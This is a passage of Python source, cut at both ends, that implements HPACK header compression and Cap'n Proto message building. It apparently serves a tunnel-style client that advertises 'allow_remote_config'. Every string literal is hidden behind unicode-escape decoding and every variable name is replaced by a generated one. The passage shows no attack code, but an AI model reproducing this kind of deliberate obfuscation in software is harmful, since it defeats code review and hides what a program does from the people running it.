(codecs.decode('\\u0069\\u0066\\u002d\\u006d\\u006f\\u0064\\u0069\\u0066\\u0069\\u0065\\u0064\\u002d\\u0073\\u0069\\u006e\\u0063\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0069\\u0066\\u002d\\u006e\\u006f\\u006e\\u0065\\u002d\\u006d\\u0061\\u0074\\u0063\\u0068', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0069\\u0066\\u002d\\u0072\\u0061\\u006e\\u0067\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0069\\u0066\\u002d\\u0075\\u006e\\u006d\\u006f\\u0064\\u0069\\u0066\\u0069\\u0065\\u0064\\u002d\\u0073\\u0069\\u006e\\u0063\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u006c\\u0061\\u0073\\u0074\\u002d\\u006d\\u006f\\u0064\\u0069\\u0066\\u0069\\u0065\\u0064', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u006c\\u0069\\u006e\\u006b', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u006d\\u0061\\u0078\\u002d\\u0066\\u006f\\u0072\\u0077\\u0061\\u0072\\u0064\\u0073', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0070\\u0072\\u006f\\u0078\\u0079\\u002d\\u0061\\u0075\\u0074\\u0068\\u0065\\u006e\\u0074\\u0069\\u0063\\u0061\\u0074\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0070\\u0072\\u006f\\u0078\\u0079\\u002d\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0072\\u0061\\u006e\\u0067\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0072\\u0065\\u0066\\u0065\\u0072\\u0065\\u0072', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0072\\u0065\\u0066\\u0072\\u0065\\u0073\\u0068', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0079\\u002d\\u0061\\u0066\\u0074\\u0065\\u0072', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0073\\u0065\\u0074\\u002d\\u0063\\u006f\\u006f\\u006b\\u0069\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u0063\\u0074\\u002d\\u0074\\u0072\\u0061\\u006e\\u0073\\u0070\\u006f\\u0072\\u0074\\u002d\\u0073\\u0065\\u0063\\u0075\\u0072\\u0069\\u0074\\u0079', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0066\\u0065\\u0072\\u002d\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0075\\u0073\\u0065\\u0072\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0076\\u0061\\u0072\\u0079', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0076\\u0069\\u0061', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0077\\u0077\\u0077\\u002d\\u0061\\u0075\\u0074\\u0068\\u0065\\u006e\\u0074\\u0069\\u0063\\u0061\\u0074\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')))
HUFFMAN_CODES = (8184, 8388568, 268435426, 268435427, 268435428, 268435429, 268435430, 268435431, 268435432, 16777194, 1073741820, 268435433, 268435434, 1073741821, 268435435, 268435436, 268435437, 268435438, 268435439, 268435440, 268435441, 268435442, 1073741822, 268435443, 268435444, 268435445, 268435446, 268435447, 268435448, 268435449, 268435450, 268435451, 20, 1016, 1017, 4090, 8185, 21, 248, 2042, 1018, 1019, 249, 2043, 250, 22, 23, 24, 0, 1, 2, 25, 26, 27, 28, 29, 30, 31, 92, 251, 32764, 32, 4091, 1020, 8186, 33, 93, 94, 95, 96, 97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 252, 115, 253, 8187, 524272, 8188, 16380, 34, 32765, 3, 35, 4, 36, 5, 37, 38, 39, 6, 116, 117, 40, 41, 42, 7, 43, 118, 44, 8, 9, 45, 119, 120, 121, 122, 123, 32766, 2044, 16381, 8189, 268435452, 1048550, 4194258, 1048551, 1048552, 4194259, 4194260, 4194261, 8388569, 4194262, 8388570, 8388571, 8388572, 8388573, 8388574, 16777195, 8388575, 16777196, 16777197, 4194263, 8388576, 16777198, 8388577, 8388578, 8388579, 8388580, 2097116, 4194264, 8388581, 4194265, 8388582, 8388583, 16777199, 4194266, 2097117, 1048553, 4194267, 4194268, 8388584, 8388585, 2097118, 8388586, 4194269, 4194270, 16777200, 2097119, 4194271, 8388587, 8388588, 2097120, 2097121, 4194272, 2097122, 8388589, 4194273, 8388590, 8388591, 1048554, 4194274, 4194275, 4194276, 8388592, 4194277, 4194278, 8388593, 67108832, 67108833, 1048555, 524273, 4194279, 8388594, 4194280, 33554412, 67108834, 67108835, 67108836, 134217694, 134217695, 67108837, 16777201, 33554413, 524274, 2097123, 67108838, 134217696, 134217697, 67108839, 134217698, 16777202, 2097124, 2097125, 67108840, 67108841, 268435453, 134217699, 134217700, 134217701, 1048556, 16777203, 1048557, 2097126, 4194281, 2097127, 2097128, 8388595, 4194282, 4194283, 33554414, 33554415, 16777204, 16777205, 67108842, 8388596, 67108843, 134217702, 67108844, 67108845, 134217703, 134217704, 134217705, 134217706, 134217707, 268435454, 134217708, 134217709, 134217710, 134217711, 134217712, 67108846, 1073741823)
HUFFMAN_LENGTHS = (13, 23, 28, 28, 28, 28, 28, 28, 28, 24, 30, 28, 28, 30, 28, 28, 28, 28, 28, 28, 28, 28, 30, 28, 28, 28, 28, 28, 28, 28, 28, 28, 6, 10, 10, 12, 13, 6, 8, 11, 10, 10, 8, 11, 8, 6, 6, 6, 5, 5, 5, 6, 6, 6, 6, 6, 6, 6, 7, 8, 15, 6, 12, 10, 13, 6, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 7, 8, 7, 8, 13, 19, 13, 14, 6, 15, 5, 6, 5, 6, 5, 6, 6, 6, 5, 7, 7, 6, 6, 6, 5, 6, 7, 6, 5, 5, 6, 7, 7, 7, 7, 7, 15, 11, 14, 13, 28, 20, 22, 20, 20, 22, 22, 22, 23, 22, 23, 23, 23, 23, 23, 24, 23, 24, 24, 22, 23, 24, 23, 23, 23, 23, 21, 22, 23, 22, 23, 23, 24, 22, 21, 20, 22, 22, 23, 23, 21, 23, 22, 22, 24, 21, 22, 23, 23, 21, 21, 22, 21, 23, 22, 23, 23, 20, 22, 22, 22, 23, 22, 22, 23, 26, 26, 20, 19, 22, 23, 22, 25, 26, 26, 26, 27, 27, 26, 24, 25, 19, 21, 26, 27, 27, 26, 27, 24, 21, 21, 26, 26, 28, 27, 27, 27, 20, 24, 20, 21, 22, 21, 21, 23, 22, 22, 25, 25, 24, 24, 26, 23, 26, 27, 26, 26, 27, 27, 27, 27, 27, 28, 27, 27, 27, 27, 27, 26, 30)

def O0_fn_5():
    O0_var_688 = [None, None, -1, 0]
    for O0_var_689, (O0_var_690, O0_var_691) in enumerate(zip(HUFFMAN_CODES, HUFFMAN_LENGTHS)):
        O0_var_692 = O0_var_688
        for O0_var_693 in range(O0_var_691 - 1, -1, -1):
            O0_var_694 = O0_var_690 >> O0_var_693 & 1
            if O0_var_692[O0_var_694] is None:
                O0_var_692[O0_var_694] = [None, None, -1, O0_var_692[3] + 1]
            O0_var_692 = O0_var_692[O0_var_694]
        O0_var_692[2] = O0_var_689
    return O0_var_688
HUFFMAN_TREE = O0_fn_5()

def O0_fn_6(data):
    O0_var_695 = bytearray()
    O0_var_696 = HUFFMAN_TREE
    O0_var_697 = 0
    O0_var_698 = 0
    for O0_var_699 in data:
        for O0_var_700 in range(7, -1, -1):
            O0_var_701 = O0_var_699 >> O0_var_700 & 1
            O0_var_697 = O0_var_697 << 1 | O0_var_701
            O0_var_698 += 1
            O0_var_696 = O0_var_696[O0_var_701]
            if O0_var_696 is None:
                raise ValueError(codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0048\\u0075\\u0066\\u0066\\u006d\\u0061\\u006e\\u0020\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'))
            if O0_var_696[2] >= 0:
                if O0_var_696[2] == 256:
                    raise ValueError(codecs.decode('\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0048\\u0075\\u0066\\u0066\\u006d\\u0061\\u006e\\u0020\\u0045\\u004f\\u0053\\u0020\\u0069\\u006e\\u0073\\u0069\\u0064\\u0065\\u0020\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'))
                O0_var_695.append(O0_var_696[2])
                O0_var_696 = HUFFMAN_TREE
                O0_var_697 = 0
                O0_var_698 = 0
    if O0_var_698 > 7 or O0_var_697 != (1 << O0_var_698) - 1:
        raise ValueError(codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0048\\u0075\\u0066\\u0066\\u006d\\u0061\\u006e\\u0020\\u0070\\u0061\\u0064\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'))
    return bytes(O0_var_695)

def O0_fn_7(data, O0_var_702, O0_var_703):
    if O0_var_702 >= len(data):
        raise ValueError(codecs.decode('\\u0074\\u0072\\u0075\\u006e\\u0063\\u0061\\u0074\\u0065\\u0064\\u0020\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'))
    O0_var_704 = data[O0_var_702]
    O0_var_702 += 1
    O0_var_705 = (1 << O0_var_703) - 1
    O0_var_706 = O0_var_704 & O0_var_705
    if O0_var_706 < O0_var_705:
        return (O0_var_706, O0_var_702)
    O0_var_707 = 0
    while True:
        if O0_var_702 >= len(data):
            raise ValueError(codecs.decode('\\u0074\\u0072\\u0075\\u006e\\u0063\\u0061\\u0074\\u0065\\u0064\\u0020\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'))
        O0_var_708 = data[O0_var_702]
        O0_var_702 += 1
        O0_var_706 += (O0_var_708 & 127) << O0_var_707
        if O0_var_708 & 128 == 0:
            return (O0_var_706, O0_var_702)
        O0_var_707 += 7
        if O0_var_707 > 28:
            raise ValueError(codecs.decode('\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072\\u0020\\u0074\\u006f\\u006f\\u0020\\u006c\\u0061\\u0072\\u0067\\u0065', 'unicode_escape'))

def O0_fn_8(data, O0_var_709):
    if O0_var_709 >= len(data):
        raise ValueError(codecs.decode('\\u0074\\u0072\\u0075\\u006e\\u0063\\u0061\\u0074\\u0065\\u0064\\u0020\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'))
    O0_var_710 = bool(data[O0_var_709] & 128)
    O0_var_711, O0_var_709 = O0_fn_7(data, O0_var_709, 7)
    O0_var_712 = O0_var_709 + O0_var_711
    if O0_var_712 > len(data):
        raise ValueError(codecs.decode('\\u0074\\u0072\\u0075\\u006e\\u0063\\u0061\\u0074\\u0065\\u0064\\u0020\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067\\u0020\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'))
    O0_var_713 = data[O0_var_709:O0_var_712]
    return (O0_fn_6(O0_var_713) if O0_var_710 else O0_var_713, O0_var_712)

class HpackDecoder:

    def __init__(self):
        self.dynamic = deque()
        self.dynamic_size = 0
        self.max_size = 4096

    def table_entry(self, O0_var_714):
        if O0_var_714 <= 0:
            raise ValueError(codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0069\\u006e\\u0064\\u0065\\u0078', 'unicode_escape'))
        if O0_var_714 <= len(STATIC_TABLE):
            return STATIC_TABLE[O0_var_714 - 1]
        O0_var_715 = O0_var_714 - len(STATIC_TABLE) - 1
        if O0_var_715 < 0 or O0_var_715 >= len(self.dynamic):
            raise ValueError(codecs.decode('\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0064\\u0079\\u006e\\u0061\\u006d\\u0069\\u0063\\u0020\\u0069\\u006e\\u0064\\u0065\\u0078\\u0020\\u006f\\u0075\\u0074\\u0020\\u006f\\u0066\\u0020\\u0072\\u0061\\u006e\\u0067\\u0065', 'unicode_escape'))
        return self.dynamic[O0_var_715]

    def add(self, name, O0_var_716):
        O0_var_717 = 32 + len(name) + len(O0_var_716)
        if O0_var_717 > self.max_size:
            self.dynamic.clear()
            self.dynamic_size = 0
            return
        while self.dynamic and self.dynamic_size + O0_var_717 > self.max_size:
            O0_var_718, O0_var_719 = self.dynamic.pop()
            self.dynamic_size -= 32 + len(O0_var_718) + len(O0_var_719)
        self.dynamic.appendleft((name, O0_var_716))
        self.dynamic_size += O0_var_717

    def decode(self, data):
        O0_var_720 = []
        O0_var_721 = 0
        while O0_var_721 < len(data):
            O0_var_722 = data[O0_var_721]
            if O0_var_722 & 128:
                O0_var_723, O0_var_721 = O0_fn_7(data, O0_var_721, 7)
                O0_var_720.append(self.table_entry(O0_var_723))
                continue
            if O0_var_722 & 64:
                O0_var_723, O0_var_721 = O0_fn_7(data, O0_var_721, 6)
                if O0_var_723:
                    O0_var_724 = self.table_entry(O0_var_723)[0]
                else:
                    O0_var_725, O0_var_721 = O0_fn_8(data, O0_var_721)
                    O0_var_724 = O0_var_725.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape')).lower()
                O0_var_726, O0_var_721 = O0_fn_8(data, O0_var_721)
                O0_var_727 = O0_var_726.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape'))
                self.add(O0_var_724, O0_var_727)
                O0_var_720.append((O0_var_724, O0_var_727))
                continue
            if O0_var_722 & 32:
                O0_var_728, O0_var_721 = O0_fn_7(data, O0_var_721, 5)
                if O0_var_728 > 4096:
                    raise ValueError(codecs.decode('\\u0048\\u0050\\u0041\\u0043\\u004b\\u0020\\u0074\\u0061\\u0062\\u006c\\u0065\\u0020\\u0073\\u0069\\u007a\\u0065\\u0020\\u0065\\u0078\\u0063\\u0065\\u0065\\u0064\\u0073\\u0020\\u006c\\u0069\\u006d\\u0069\\u0074', 'unicode_escape'))
                self.max_size = O0_var_728
                while self.dynamic and self.dynamic_size > O0_var_728:
                    O0_var_729, O0_var_730 = self.dynamic.pop()
                    self.dynamic_size -= 32 + len(O0_var_729) + len(O0_var_730)
                continue
            O0_var_723, O0_var_721 = O0_fn_7(data, O0_var_721, 4)
            if O0_var_723:
                O0_var_724 = self.table_entry(O0_var_723)[0]
            else:
                O0_var_725, O0_var_721 = O0_fn_8(data, O0_var_721)
                O0_var_724 = O0_var_725.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape')).lower()
            O0_var_726, O0_var_721 = O0_fn_8(data, O0_var_721)
            O0_var_720.append((O0_var_724, O0_var_726.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape'))))
        return O0_var_720

def O0_fn_9(O0_var_731, O0_var_732, O0_var_733):
    O0_var_734 = (1 << O0_var_732) - 1
    if O0_var_731 < O0_var_734:
        return bytes((O0_var_733 | O0_var_731,))
    O0_var_735 = bytearray((O0_var_733 | O0_var_734,))
    O0_var_731 -= O0_var_734
    while O0_var_731 >= 128:
        O0_var_735.append(O0_var_731 & 127 | 128)
        O0_var_731 >>= 7
    O0_var_735.append(O0_var_731)
    return bytes(O0_var_735)

def O0_fn_10(O0_var_736):
    O0_var_737 = O0_var_736.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')) if isinstance(O0_var_736, str) else O0_var_736
    return O0_fn_9(len(O0_var_737), 7, 0) + O0_var_737

def O0_fn_11(headers):
    O0_var_738 = bytearray()
    for O0_var_739, O0_var_740 in headers:
        if O0_var_739 == codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape') and O0_var_740 == codecs.decode('\\u0032\\u0030\\u0030', 'unicode_escape'):
            O0_var_738.append(136)
        elif O0_var_739 == codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape') and O0_var_740 == codecs.decode('\\u0032\\u0030\\u0034', 'unicode_escape'):
            O0_var_738.append(137)
        elif O0_var_739 == codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape') and O0_var_740 == codecs.decode('\\u0032\\u0030\\u0036', 'unicode_escape'):
            O0_var_738.append(138)
        elif O0_var_739 == codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape') and O0_var_740 == codecs.decode('\\u0033\\u0030\\u0034', 'unicode_escape'):
            O0_var_738.append(139)
        elif O0_var_739 == codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape') and O0_var_740 == codecs.decode('\\u0034\\u0030\\u0030', 'unicode_escape'):
            O0_var_738.append(140)
        elif O0_var_739 == codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape') and O0_var_740 == codecs.decode('\\u0034\\u0030\\u0034', 'unicode_escape'):
            O0_var_738.append(141)
        elif O0_var_739 == codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape') and O0_var_740 == codecs.decode('\\u0035\\u0030\\u0030', 'unicode_escape'):
            O0_var_738.append(142)
        else:
            O0_var_738.extend(O0_fn_9(0, 4, 0))
            O0_var_738.extend(O0_fn_10(O0_var_739))
            O0_var_738.extend(O0_fn_10(O0_var_740))
    return bytes(O0_var_738)

class CapnpBuilder:

    def __init__(self):
        self.words = []

    def alloc(self, O0_var_741):
        O0_var_742 = len(self.words)
        self.words.extend([0] * O0_var_741)
        return O0_var_742

    def struct_ptr(self, O0_var_743, O0_var_744, O0_var_745, O0_var_746):
        O0_var_747 = O0_var_744 - O0_var_743 - 1
        O0_var_748 = O0_var_747 << 2 & 4294967292
        O0_var_749 = O0_var_745 & 65535 | (O0_var_746 & 65535) << 16
        self.words[O0_var_743] = O0_var_748 | O0_var_749 << 32

    def set_u8(self, O0_var_750, O0_var_751, O0_var_752):
        O0_var_753 = 255 << O0_var_751 * 8
        self.words[O0_var_750] = self.words[O0_var_750] & ~O0_var_753 | (O0_var_752 & 255) << O0_var_751 * 8

    def set_u16(self, O0_var_754, O0_var_755, O0_var_756):
        O0_var_757 = 65535 << O0_var_755 * 8
        self.words[O0_var_754] = self.words[O0_var_754] & ~O0_var_757 | (O0_var_756 & 65535) << O0_var_755 * 8

    def set_u32(self, O0_var_758, O0_var_759, O0_var_760):
        O0_var_761 = 4294967295 << O0_var_759 * 8
        self.words[O0_var_758] = self.words[O0_var_758] & ~O0_var_761 | (O0_var_760 & 4294967295) << O0_var_759 * 8

    def set_u64(self, O0_var_762, O0_var_763):
        self.words[O0_var_762] = O0_var_763 & 18446744073709551615

    def write_bytes(self, O0_var_764, O0_var_765, text=False):
        O0_var_766 = O0_var_765.encode() if isinstance(O0_var_765, str) else bytes(O0_var_765)
        O0_var_767 = len(O0_var_766) + 1 if text else len(O0_var_766)
        O0_var_768 = self.alloc((O0_var_767 + 7) // 8)
        for O0_var_769, O0_var_770 in enumerate(O0_var_766):
            self.set_u8(O0_var_768 + O0_var_769 // 8, O0_var_769 % 8, O0_var_770)
        O0_var_771 = O0_var_768 - O0_var_764 - 1
        O0_var_772 = (O0_var_771 << 2 | 1) & 4294967295
        O0_var_773 = 2 | (O0_var_767 & 536870911) << 3
        self.words[O0_var_764] = O0_var_772 | O0_var_773 << 32

    def write_text_list(self, O0_var_774, O0_var_775):
        if not O0_var_775:
            self.words[O0_var_774] = 0
            return
        O0_var_776 = self.alloc(len(O0_var_775))
        O0_var_777 = O0_var_776 - O0_var_774 - 1
        self.words[O0_var_774] = (O0_var_777 << 2 | 1) & 4294967295 | (6 | len(O0_var_775) << 3) << 32
        for O0_var_778, O0_var_779 in enumerate(O0_var_775):
            self.write_bytes(O0_var_776 + O0_var_778, O0_var_779, True)

    def write_struct_list(self, O0_var_780, O0_var_781, O0_var_782, O0_var_783, O0_var_784):
        O0_var_785 = self.alloc(1)
        O0_var_786 = O0_var_782 + O0_var_783
        O0_var_787 = self.alloc(O0_var_781 * O0_var_786)
        O0_var_788 = O0_var_785 - O0_var_780 - 1
        self.words[O0_var_780] = (O0_var_788 << 2 | 1) & 4294967295 | (O0_var_781 * O0_var_786 << 3 | 7) << 32
        self.words[O0_var_785] = O0_var_781 << 2 | O0_var_782 << 32 | O0_var_783 << 48
        for O0_var_789 in range(O0_var_781):
            O0_var_784(O0_var_789, O0_var_787 + O0_var_789 * O0_var_786)

    def finish(self):
        return struct.pack(codecs.decode('\\u003c\\u0049\\u0049', 'unicode_escape'), 0, len(self.words)) + b''.join((struct.pack(codecs.decode('\\u003c\\u0051', 'unicode_escape'), O0_var_790) for O0_var_790 in self.words))

def O0_fn_12(O0_var_791):
    O0_var_792 = CapnpBuilder()
    O0_var_793, O0_var_794, O0_var_795 = (O0_var_792.alloc(1), O0_var_792.alloc(1), O0_var_792.alloc(1))
    O0_var_792.struct_ptr(O0_var_793, O0_var_794, 1, 1)
    O0_var_792.set_u16(O0_var_794, 0, 8)
    O0_var_796 = O0_var_792.alloc(1)
    O0_var_792.alloc(1)
    O0_var_792.struct_ptr(O0_var_795, O0_var_796, 1, 1)
    O0_var_792.set_u32(O0_var_796, 0, O0_var_791)
    return O0_var_792.finish()

def O0_fn_13(O0_var_797, O0_var_798, O0_var_799, O0_var_800, O0_var_801, O0_var_802):
    O0_var_803 = CapnpBuilder()
    O0_var_804, O0_var_805, O0_var_806 = (O0_var_803.alloc(1), O0_var_803.alloc(1), O0_var_803.alloc(1))
    O0_var_803.struct_ptr(O0_var_804, O0_var_805, 1, 1)
    O0_var_803.set_u16(O0_var_805, 0, 2)
    O0_var_807, O0_var_808, O0_var_809 = (O0_var_803.alloc(1), O0_var_803.alloc(1), O0_var_803.alloc(1))
    O0_var_810, O0_var_811, O0_var_809 = (O0_var_803.alloc(1), O0_var_803.alloc(1), O0_var_803.alloc(1))
    O0_var_803.struct_ptr(O0_var_806, O0_var_807, 3, 3)
    O0_var_803.set_u32(O0_var_807, 0, O0_var_797)
    O0_var_803.set_u64(O0_var_808, 17804583019846587543)
    O0_var_812, O0_var_813 = (O0_var_803.alloc(1), O0_var_803.alloc(1))
    O0_var_803.struct_ptr(O0_var_810, O0_var_812, 1, 1)
    O0_var_803.set_u16(O0_var_812, 4, 1)
    O0_var_814 = O0_var_803.alloc(1)
    O0_var_803.alloc(1)
    O0_var_803.struct_ptr(O0_var_813, O0_var_814, 1, 1)
    O0_var_803.set_u32(O0_var_814, 0, O0_var_798)
    O0_var_815, O0_var_809 = (O0_var_803.alloc(1), O0_var_803.alloc(1))
    O0_var_803.struct_ptr(O0_var_811, O0_var_815, 0, 2)
    O0_var_816, O0_var_817, O0_var_818, O0_var_819 = (O0_var_803.alloc(1), O0_var_803.alloc(1), O0_var_803.alloc(1), O0_var_803.alloc(1))
    O0_var_803.struct_ptr(O0_var_815, O0_var_816, 1, 3)
    O0_var_803.set_u8(O0_var_816, 0, O0_var_802)
    O0_var_820, O0_var_821 = (O0_var_803.alloc(1), O0_var_803.alloc(1))
    O0_var_803.struct_ptr(O0_var_817, O0_var_820, 0, 2)
    O0_var_803.write_bytes(O0_var_820, O0_var_799, True)
    O0_var_803.write_bytes(O0_var_821, O0_var_800)
    O0_var_803.write_bytes(O0_var_818, O0_var_801)
    O0_var_822, O0_var_823, O0_var_809 = (O0_var_803.alloc(1), O0_var_803.alloc(1), O0_var_803.alloc(1))
    O0_var_803.struct_ptr(O0_var_819, O0_var_822, 1, 2)
    O0_var_824, O0_var_825, O0_var_826, O0_var_827 = (O0_var_803.alloc(1), O0_var_803.alloc(1), O0_var_803.alloc(1), O0_var_803.alloc(1))
    O0_var_803.struct_ptr(O0_var_823, O0_var_824, 0, 4)
    O0_var_803.write_bytes(O0_var_824, uuid.uuid4().bytes)
    O0_var_803.write_text_list(O0_var_825, [codecs.decode('\\u0073\\u0065\\u0072\\u0069\\u0061\\u006c\\u0069\\u007a\\u0065\\u0064\\u005f\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape'), codecs.decode('\\u0061\\u006c\\u006c\\u006f\\u0077\\u005f\\u0072\\u0065\\u006d\\u006f\\u0074\\u0065\\u005f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape')])
    O0_var_803.write_bytes(O0_var_826, codecs.decode('\\u0032\\u0030\\u0032\\u0034\\u002e\\u0031\\u0030\\u002e\\u0030\\u002d\\u004e\\u0065\\u0078\\u0075\\u0073', 'unicode_escape'), True)
    O0_var_803.write_bytes(O0_var_827, codecs.decode('\\u004e\\u0065\\u0078\\u0075\\u0073\\u002d\\u0050\\u0079\\u0074\\u0068\\u006f\\u006e', 'unicode_escape'), True)
    return O0_var_803.finish()

def O0_fn_14(O0_var_828):
    O0_var_829 = []
    O0_var_830 = 0
    while len(O0_var_828) - O0_var_830 >= 8:
        O0_var_831, O0_var_832 = struct.unpack_from(codecs.decode('\\u003c\\u0049\\u0049', 'unicode_escape'), O0_var_828, O0_var_830)
        O0_var_833 = O0_var_831 + 1
        O0_var_834 = O0_var_833 + 1
        O0_var_835 = O0_var_834 * 4
        if O0_var_835 % 8:
            O0_var_835 += 4
        if len(O0_var_828) - O0_var_830 < O0_var_835:
            break
        O0_var_836 = [O0_var_832]
        for O0_var_837 in range(1, O0_var_833):
            O0_var_836.append(struct.unpack_from(codecs.decode('\\u003c\\u0049', 'unicode_escape'), O0_var_828, O0_var_830 + 4 + O0_var_837 * 4)[0])
        O0_var_838 = O0_var_835 + sum(O0_var_836) * 8
        if len(O0_var_828) - O0_var_830 < O0_var_838:
            break
        if O0_var_833 != 1:
            raise ValueError(codecs.decode('\\u006d\\u0075\\u006c\\u0074\\u0069\\u002d\\u0073\\u0065\\u0067\\u006d\\u0065\\u006e\\u0074\\u0020\\u0043\\u0061\\u0070\\u0027\\u006e\\u0020\\u0050\\u0072\\u006f\\u0074\\u006f\\u0020\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065\\u0020\\u0069\\u0073\\u0020\\u006e\\u006f\\u0074\\u0020\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064', 'unicode_escape'))
        O0_var_829.append(O0_var_828[O0_var_830 + O0_var_835:O0_var_830 + O0_var_838])
        O0_var_830 += O0_var_838
    return (O0_var_829, O0_var_828[O0_var_830:])

def O0_fn_15(O0_var_839, O0_var_840):
    O0_var_841 = O0_var_839[O0_var_840]
    if O0_var_841 & 3 != 0:
        raise ValueError(codecs.decode('\\u0065\\u0078\\u0070\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0043\\u0061\\u0070\\u0027\\u006e\\u0020\\u0050\\u0072\\u006f\\u0074\\u006f\\u0020\\u0073\\u0074\\u0072\\u0075\\u0063\\u0074\\u0020\\u0070\\u006f\\u0069\\u006e\\u0074\\u0065\\u0072', 'unicode_escape'))
    O0_var_842 = O0_var_841 >> 2 & 1073741823
    if O0_var_842 & 536870912:
        O0_var_842 -= 1073741824
    O0_var_843 = O0_var_840 + 1 + O0_var_842
    O0_var_844 = O0_var_841 >> 32 & 65535
    O0_var_845 = O0_var_841 >> 48 & 65535
    if O0_var_843 < 0 or O0_var_843 + O0_var_844 + O0_var_845 > len(O0_var_839):
